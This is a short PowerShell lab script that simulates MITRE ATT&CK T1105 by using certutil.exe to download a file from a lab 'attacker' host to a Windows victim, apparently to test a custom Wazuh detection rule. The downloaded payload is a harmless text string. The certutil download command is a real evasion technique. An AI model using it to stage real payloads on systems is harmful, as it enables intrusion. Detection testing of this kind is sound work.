# ============================================================
# Attack 11b (Replacement — Completed)
# Technique: Ingress Tool Transfer via certutil.exe (LOLBin)
# MITRE ATT&CK: T1105 (Ingress Tool Transfer)
# Source -> Target: kali-attacker (192.168.100.204:80) -> win10-victim (192.168.100.81)
#
# Custom Alert: Rule 100109 (Level 12 — if_sid 67027 / Event 4688)
# ============================================================
# WARNING: Run ONLY in an isolated lab environment you own.
# Prerequisite on Kali:
#   echo "wazuh-attack11-test" > payload.txt
#   sudo python3 -m http.server 80
# ============================================================

Get-Date -Format "yyyy-MM-dd HH:mm:ss zzz"

# Download harmless test payload using certutil LOLBin
certutil.exe -urlcache -split -f http://192.168.100.204/payload.txt C:\Windows\Temp\payload.txt

# Verify download
Get-Content C:\Windows\Temp\payload.txt

# Cleanup after testing:
# Remove-Item C:\Windows\Temp\payload.txt -Force
# certutil.exe -urlcache -split -f http://192.168.100.204/payload.txt delete
